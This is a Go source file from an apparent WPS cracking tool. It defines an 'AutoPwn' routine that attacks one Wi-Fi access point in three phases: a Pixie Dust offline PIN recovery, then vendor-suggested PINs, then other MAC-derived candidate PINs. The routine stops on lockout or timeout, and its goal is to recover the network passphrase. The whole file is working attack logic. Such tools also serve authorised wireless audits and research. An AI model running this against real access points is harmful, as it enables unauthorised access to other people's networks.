package attack

import (
	"GoOneShot/internal/ui"
	"GoOneShot/internal/wps"
)

// AutoPwn runs an automatic attack pipeline against one AP:
//
//	1. Pixie Dust (offline PIN recovery from weak nonces)
//	2. OUI-suggested PINs (vendor algorithms matching the MAC)
//	3. The remaining MAC-derived candidate PINs
//
// It stops early on success, on WPS lock, on a no-registrar timeout, or on user
// interrupt — so it never keeps hammering an AP that cannot be cracked this way.
// Returns true if the PSK was recovered.
func (c *Companion) AutoPwn(bssid string, showPixie, pixieForce bool) bool {
	ui.Stepf("Auto mode: phase 1 — Pixie Dust")
	if c.SingleConnection(bssid, "", true, false, showPixie, pixieForce, false) {
		return true
	}
	if c.autoShouldStop() {
		return false
	}

	candidates := c.autoPinCandidates(bssid)
	if len(candidates) == 0 {
		ui.Warnf("No candidate PINs for this device — nothing more to try")
		return false
	}

	ui.Stepf("Auto mode: phase 2 — trying %d candidate PIN(s)", len(candidates))
	for i, cand := range candidates {
		if Interrupted() {
			return false
		}
		ui.Infof("Candidate %d/%d: %s (%s)", i+1, len(candidates), cand.Pin, cand.Name)
		if c.SingleConnection(bssid, cand.Pin, false, false, false, false, false) {
			return true
		}
		if c.autoShouldStop() {
			return false
		}
	}
	ui.Failf("Auto mode: exhausted all candidate PINs without success")
	return false
}

// tryLikelyPins attempts the vendor-suggested and MAC-derived PINs for a BSSID,
// used as the fast first phase of both auto mode and smart bruteforce. Returns
// true on success; stops early on lock / no-registrar / interrupt (the caller
// inspects c.status to decide whether a blind sweep should still follow).
func (c *Companion) tryLikelyPins(bssid string) bool {
	cands := c.autoPinCandidates(bssid)
	if len(cands) == 0 {
		return false
	}
	ui.Stepf("Trying %d likely PIN(s) before blind bruteforce…", len(cands))
	for i, cand := range cands {
		if Interrupted() {
			return false
		}
		ui.Infof("Likely %d/%d: %s (%s)", i+1, len(cands), cand.Pin, cand.Name)
		if c.SingleConnection(bssid, cand.Pin, false, false, false, false, false) {
			return true
		}
		if c.autoShouldStop() {
			return false
		}
	}
	return false
}

// autoShouldStop reports whether the auto pipeline must abort after the last
// attempt (locked AP, no registrar / too weak link, or user interrupt). A plain
// wrong-PIN result (WSC_NACK / WPS_FAIL) is not terminal — we move on.
func (c *Companion) autoShouldStop() bool {
	switch c.status.Status {
	case "WPS_LOCKED":
		ui.Warnf("AP has WPS locked — stopping auto attack")
		return true
	case "WPS_TIMEOUT":
		ui.Warnf("No WPS registration (weak link or external registrar disabled) — stopping auto attack")
		return true
	}
	return Interrupted()
}

// autoPinCandidates returns a de-duplicated, priority-ordered list of PINs to
// try: vendor OUI-matched first, then any other MAC-derived PINs. Empty PINs are
// skipped (they cannot be sent as a registrar PIN).
func (c *Companion) autoPinCandidates(bssid string) []wps.SuggestedPin {
	seen := make(map[string]bool)
	var out []wps.SuggestedPin
	add := func(pins []wps.SuggestedPin) {
		for _, p := range pins {
			if p.Pin == "" || seen[p.Pin] {
				continue
			}
			seen[p.Pin] = true
			out = append(out, p)
		}
	}
	add(c.gen.GetSuggested(bssid))  // vendor-matched (most likely)
	add(c.gen.GetAll(bssid, false)) // other MAC-derived algorithms
	return out
}
